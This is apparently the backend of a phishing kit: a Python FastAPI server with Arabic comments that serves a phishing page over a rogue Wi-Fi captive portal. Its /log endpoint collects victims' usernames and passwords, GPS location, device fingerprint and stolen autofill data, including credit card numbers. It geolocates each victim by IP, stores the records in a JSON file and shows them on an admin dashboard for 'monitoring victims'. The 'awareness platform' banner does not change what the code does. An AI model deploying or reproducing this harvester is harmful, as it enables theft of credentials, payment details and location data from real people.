import os
import time
import json
import socket
import requests
from fastapi import FastAPI, Request
from fastapi.responses import HTMLResponse
from fastapi.staticfiles import StaticFiles
from fastapi.middleware.cors import CORSMiddleware

# إعداد خادم FastAPI
# هذا هو المحرك الرئيسي للباك إند الذي يستقبل البيانات ويعالج الطلبات
app = FastAPI(title="Deception Intelligence API")

# تفعيل الـ CORS (Cross-Origin Resource Sharing)
# يسمح هذا للمتصفح بإرسال البيانات من صفحة الويب (التي تعمل على بورت مختلف أو MyPublicWiFi) إلى هذا السيرفر
app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"], # السماح بالاتصال من أي مصدر
    allow_methods=["*"],
    allow_headers=["*"],
)

# المسارات الأساسية للمجلدات
BASE_DIR = os.path.dirname(os.path.abspath(__file__))
FRONTEND_DIR = os.path.abspath(os.path.join(BASE_DIR, "..", "frontend"))
DATA_FILE = os.path.join(BASE_DIR, "captured_data.json")

def get_local_ip():
    """هذه الدالة تقوم بجلب IP الجهاز الحالي في الشبكة (Attacker IP)"""
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.connect(("8.8.8.8", 80)) # محاكاة اتصال خارجي لمعرفة الـ IP المحلي
        ip = s.getsockname()[0]
        s.close()
        return ip
    except:
        return "127.0.0.1"

def get_ip_info(ip):
    """
    دالة ذكية لجلب معلومات الموقع الجغرافي (Geolocation) ومزود الخدمة (ISP)
    إذا كان الـ IP محلي (خاص بالشبكة الداخلية)، ستقوم بجلب معلومات الـ IP العام للسيرفر لإظهار بيانات حقيقية.
    """
    target_ip = ip
    is_local = False
    
    # فحص ما إذا كان العنوان ضمن النطاقات المحلية (192.168, 10.x, إلخ)
    if ip in ["127.0.0.1", "localhost", "::1"] or ip.startswith("192.168.") or ip.startswith("10.") or ip.startswith("172."):
        is_local = True
        try:
            # استخدام خدمة ipify لجلب الـ IP العام للسيرفر كبديل لزيادة واقعية التوثيق
            target_ip = requests.get('https://api.ipify.org', timeout=2).text
        except:
            return {"country": "Local", "city": "Private Network", "isp": "Intranet", "is_vpn": False, "timezone": "UTC"}

    try:
        # الاتصال بـ API خارجي (ip-api.com) لجلب تفاصيل جغرافية دقيقة
        # الحقول المطلوبة: الحالة، البلد، المدينة، مزود الخدمة، البروكسي، المنطقة الزمنية
        url = f"http://ip-api.com/json/{target_ip}?fields=status,message,country,city,isp,proxy,timezone,zip"
        response = requests.get(url, timeout=3)
        if response.status_code == 200:
            data = response.json()
            if data.get("status") == "success":
                result = {
                    "country": data.get("country", "Unknown"),
                    "city": data.get("city", "Unknown"),
                    "isp": data.get("isp", "Unknown"),
                    "is_vpn": data.get("proxy", False),
                    "timezone": data.get("timezone", "Unknown"),
                    "zip": data.get("zip", "Unknown")
                }
                if is_local:
                    result["city"] += " (Host Location)" # إشارة تقنية بأن الموقع المعتمد هو موقع السيرفر
                return result
    except Exception as e:
        print(f" [!] Geolocation Lookup Error: {e}")
    
    return {"country": "Unknown", "city": "Unknown", "isp": "Unknown", "is_vpn": False, "timezone": "Unknown"}

# ربط مجلد الملفات الثابتة (الصور، CSS، JS)
app.mount("/static", StaticFiles(directory=FRONTEND_DIR), name="static")

def save_entry(data):
    """دالة حفظ البيانات في ملف JSON لضمان استمراريتها حتى بعد إغلاق السيرفر"""
    entries = []
    if os.path.exists(DATA_FILE):
        with open(DATA_FILE, "r", encoding="utf-8") as f:
            try:
                entries = json.load(f)
            except: entries = []
    
    entries.append(data)
    with open(DATA_FILE, "w", encoding="utf-8") as f:
        json.dump(entries, f, indent=4, ensure_ascii=False)

@app.get("/", response_class=HTMLResponse)
async def get_index():
    """عرض صفحة التصيد الرئيسية للتجربة المحلية"""
    with open(os.path.join(FRONTEND_DIR, "index.html"), "r", encoding="utf-8") as f:
        return f.read()

@app.get("/admin", response_class=HTMLResponse)
async def get_dashboard():
    """عرض لوحة تحكم المسؤول (Dashboard) لمراقبة الضحايا"""
    with open(os.path.join(FRONTEND_DIR, "dashboard.html"), "r", encoding="utf-8") as f:
        return f.read()

@app.get("/api/data")
async def get_captured_data():
    """API تستخدمه لوحة التحكم لجلب قائمة البيانات المخزنة"""
    if os.path.exists(DATA_FILE):
        with open(DATA_FILE, "r", encoding="utf-8") as f:
            return json.load(f)
    return []

@app.post("/log")
async def log_capture(request: Request):
    """
    المحطة الأهم: استقبال البيانات المسروقة من صفحة التصيد.
    هنا يتم تحليل البيانات وتحويلها لمعلومات استخباراتية.
    """
    try:
        data = await request.json()
        client_ip = request.client.host # IP الضحية الحقيقي
        user_agent = request.headers.get("user-agent") # نوع المتصفح والنظام
        
        # تحليل الموقع الجغرافي بناءً على الـ IP
        geo_info = get_ip_info(client_ip)
        
        # بناء كائن البيانات النهائي (Victim Profile)
        entry = {
            "timestamp": time.time(),
            "ip": client_ip,
            "geo": geo_info,
            "username": data.get("username"),
            "password": data.get("password"),
            "user_agent": user_agent,
            "lat": data.get("lat"),
            "lon": data.get("lon"),
            "local_ip": data.get("local_ip", "Unknown"),
            "device_info": data.get("device_info", {})
        }
        
        # حفظ البيانات وطباعتها في الكونسول للمراقبة
        save_entry(entry)
        
        # تنسيق مخرجات الكونسول (CMD) بشكل شامل ومرتب
        device = entry.get('device_info', {})
        autofill = device.get('autofill_data', {})
        
        print("\n")
        print("╔" + "═"*62 + "╗")
        print("║" + "  🎯  تم اصطياد هدف جديد!  -  NEW TARGET CAPTURED  ".center(62) + "║")
        print("║" + f"  ⏰  {time.strftime('%Y-%m-%d  %H:%M:%S')}  ".center(62) + "║")
        print("╠" + "═"*62 + "╣")
        
        print("║  📋  بيانات الدخول (Credentials)".ljust(63) + "║")
        print("║" + "─"*62 + "║")
        print(f"║  👤  المستخدم:    {entry['username']}".ljust(63) + "║")
        print(f"║  🔑  كلمة المرور:  {entry.get('password', 'N/A')}".ljust(63) + "║")
        
        print("╠" + "═"*62 + "╣")
        print("║  🌍  الموقع الجغرافي (Geolocation)".ljust(63) + "║")
        print("║" + "─"*62 + "║")
        print(f"║  🏳️  البلد:       {geo_info.get('country', 'Unknown')}".ljust(63) + "║")
        print(f"║  🏙️  المدينة:     {geo_info.get('city', 'Unknown')}".ljust(63) + "║")
        print(f"║  📡  مزود الخدمة: {geo_info.get('isp', 'Unknown')}".ljust(63) + "║")
        print(f"║  🕐  المنطقة:     {geo_info.get('timezone', 'Unknown')}".ljust(63) + "║")
        print(f"║  📍  GPS:         Lat: {entry.get('lat', 'N/A')}, Lon: {entry.get('lon', 'N/A')}".ljust(63) + "║")
        vpn_status = "✅ نعم (مكتشف)" if geo_info.get('is_vpn') else "❌ لا"
        print(f"║  🛡️  VPN/Proxy:   {vpn_status}".ljust(63) + "║")
        
        print("╠" + "═"*62 + "╣")
        print("║  💻  بصمة الجهاز (Device Fingerprint)".ljust(63) + "║")
        print("║" + "─"*62 + "║")
        print(f"║  🖥️  النظام:      {device.get('platform', 'N/A')}".ljust(63) + "║")
        print(f"║  🌐  المتصفح:     {entry.get('user_agent', 'N/A')[:50]}".ljust(63) + "║")
        print(f"║  🎮  كرت الشاشة:  {device.get('gpu_renderer', device.get('gpu', 'N/A'))[:45]}".ljust(63) + "║")
        print(f"║  ⚙️  المعالج:     {device.get('cores', 'N/A')} أنوية".ljust(63) + "║")
        print(f"║  💾  الذاكرة:     {device.get('ram', 'N/A')}".ljust(63) + "║")
        print(f"║  📱  الشاشة:      {device.get('screen', 'N/A')}".ljust(63) + "║")
        print(f"║  🔋  البطارية:    {device.get('battery', 'N/A')}".ljust(63) + "║")
        print(f"║  🌐  اللغة:       {device.get('language', 'N/A')}".ljust(63) + "║")
        print(f"║  ✋  اللمس:       {device.get('touch', 'N/A')}".ljust(63) + "║")
        
        if autofill:
            print("╠" + "═"*62 + "╣")
            print("║  ⚠️  بيانات Autofill المسروقة!".ljust(63) + "║")
            print("║" + "─"*62 + "║")
            if autofill.get('name'): print(f"║  📛  الاسم:       {autofill['name']}".ljust(63) + "║")
            if autofill.get('phone'): print(f"║  📞  الهاتف:      {autofill['phone']}".ljust(63) + "║")
            if autofill.get('personal_email'): print(f"║  📧  الإيميل:     {autofill['personal_email']}".ljust(63) + "║")
            if autofill.get('credit_card'): print(f"║  💳  البطاقة:     {autofill['credit_card']}".ljust(63) + "║")
        
        print("╠" + "═"*62 + "╣")
        print(f"║  🔗  IP الهدف:    {entry['ip']}".ljust(63) + "║")
        print(f"║  🔗  IP المحلي:   {entry.get('local_ip', 'N/A')}".ljust(63) + "║")
        print("╚" + "═"*62 + "╝")
        print("")
        
        return {"status": "success"}
    except Exception as e:
        print(f" [!] Error logging data: {e}")
        return {"status": "error", "message": str(e)}

if __name__ == "__main__":
    import uvicorn
    local_ip = get_local_ip()
    print("\n")
    print("╔" + "═"*62 + "╗")
    print("║" + "  🛡️  منصة التوعية بالأمن السيبراني  ".center(62) + "║")
    print("║" + "  Cybersecurity Awareness Platform  ".center(62) + "║")
    print("╠" + "═"*62 + "╣")
    print("║                                                              ║")
    print(f"║  📡  عنوان السيرفر:  {local_ip}:8001".ljust(63) + "║")
    print("║                                                              ║")
    print("║" + "─"*62 + "║")
    print("║  🖥️  لوحة التحكم (للمراقبة):".ljust(63) + "║")
    print(f"║     👉  http://{local_ip}:8001/admin".ljust(63) + "║")
    print(f"║     👉  http://localhost:8001/admin".ljust(63) + "║")
    print("║                                                              ║")
    print("║" + "─"*62 + "║")
    print("║  🎣  صفحة التصيد (اللي تطلع للضحية):".ljust(63) + "║")
    print(f"║     👉  http://{local_ip}:8001/".ljust(63) + "║")
    print("║     (أو عبر MyPublicWiFi تلقائياً عند الاتصال بالشبكة)".ljust(63) + "║")
    print("║                                                              ║")
    print("╠" + "═"*62 + "╣")
    print("║  ⏳  بانتظار الضحايا...  (اضغط Ctrl+C للإيقاف)".ljust(63) + "║")
    print("╚" + "═"*62 + "╝")
    print("")
    uvicorn.run(app, host="0.0.0.0", port=8001)
